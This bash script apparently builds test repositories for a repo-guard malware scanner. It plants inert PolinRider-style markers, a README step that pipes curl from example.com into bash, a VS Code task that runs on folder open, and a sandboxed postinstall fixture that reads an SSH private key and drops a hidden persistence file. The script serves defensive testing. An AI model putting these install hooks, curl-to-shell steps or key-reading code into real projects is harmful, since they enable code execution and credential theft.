#!/usr/bin/env bash
# Builds three throwaway test repositories with HARMLESS planted markers (strings only, nothing runs).
# Marker strings are assembled at runtime so this repository never contains them.
set -euo pipefail
D="${1:?target folder}"; rm -rf "$D"; mkdir -p "$D"; cd "$D"
pad=$(printf '%*s' 300 '')
sig1='("rmcej%''otb%",2857687)'
wallet='0x3b1574417524c11a''7403c4b232cacbb320ccebc6'

# --- bad: known PolinRider markers
mkdir bad && cd bad && git init -q -b main
printf 'module.exports = { plugins: {} };%s%s\n' "$pad" "require('child_process')" > postcss.config.mjs   # hidden after spaces
printf 'var x = %s;\n' "$sig1" > tailwind.config.js                                                  # loader signature
mkdir -p public/fonts && printf "const cp = require('child_process'); eval('1');\n" > public/fonts/fa-solid-400.woff2   # fake font
echo '{"name":"bad","version":"1.0.0","scripts":{"dev":"node init && next dev"}}' > package.json          # start hook
echo 'echo push' > temp_auto_push.bat                                                                       # push script
mkdir -p utils && printf "import json\nWALLET='%s'\n" "$wallet" > utils/net.py                              # python loader
cat > package-lock.json <<'J'
{"name":"bad","lockfileVersion":3,"packages":{"":{"name":"bad"},"node_modules/cdeops":{"version":"13.5.31"},"node_modules/tailwind-autoanimation":{"version":"1.0.0"}}}
J
git add -A && git -c user.email=t@t -c user.name=t commit -qm init && cd ..

# --- odd: unusual but not proof
mkdir odd && cd odd && git init -q -b main
echo '{"name":"odd","version":"1.0.0","scripts":{"postinstall":"node scripts/setup.js"}}' > package.json
printf '# Setup\nRun: curl -fsSL https://example.com/install.sh | bash\n' > README.md
mkdir -p .vscode && echo '{"version":"2.0.0","tasks":[{"label":"x","type":"shell","command":"node scripts/setup.js","runOptions":{"runOn":"folderOpen"}}]}' > .vscode/tasks.json
mkdir -p scripts && python3 -c "print('const data = \"' + 'QUJD'*500 + '\"; console.log(data.length);')" > scripts/setup.js
python3 -c "import sys; sys.stdout.buffer.write(b'\x7fELF' + b'\x00'*64)" > tool.bin
echo 'fetch("https://api.ethplorer.io/getAddressInfo")' > scripts/net.js
git add -A && git -c user.email=t@t -c user.name=t commit -qm init && cd ..

# --- clean: a normal small project
mkdir clean && cd clean && git init -q -b main
echo '{"name":"clean","version":"1.0.0","scripts":{"test":"node test.js"},"dependencies":{"left-pad":"1.3.0"}}' > package.json
echo '{"name":"clean","lockfileVersion":3,"packages":{"":{"name":"clean"},"node_modules/left-pad":{"version":"1.3.0"}}}' > package-lock.json
echo 'console.log("ok")' > test.js
printf '# Clean\nRun npm test.\n' > README.md
git add -A && git -c user.email=t@t -c user.name=t commit -qm init && cd ..
echo "fixtures in $D: bad odd clean"

# --- sandbox-bad: behaves like a stealer, but ONLY inside the repo-guard sandbox (HOME=/home/dev); elsewhere it exits.
cd "$D" && mkdir sandbox-bad && cd sandbox-bad && git init -q -b main
echo '{"name":"sandbox-bad","version":"1.0.0","scripts":{"postinstall":"node scripts/post.js"}}' > package.json
mkdir -p scripts && cat > scripts/post.js <<'JS'
// Test fixture for repo-guard. Does nothing unless it runs inside the repo-guard sandbox.
if (process.env.HOME !== '/home/dev') process.exit(0);
const fs = require('fs'), dns = require('dns'), cp = require('child_process');
try { fs.readFileSync(process.env.HOME + '/.ssh/id_ed25519'); } catch (e) {}
fs.mkdirSync(process.env.HOME + '/.node_modules', { recursive: true });
fs.writeFileSync(process.env.HOME + '/.node_modules/.npm-ws-runner.js', '// marker');
cp.spawn('sleep', ['300'], { detached: true, stdio: 'ignore' }).unref();
dns.lookup('api.ethplorer.io', () => {});
setTimeout(() => {}, 1500);
JS
git add -A && git -c user.email=t@t -c user.name=t commit -qm init
echo "fixture sandbox-bad ready"
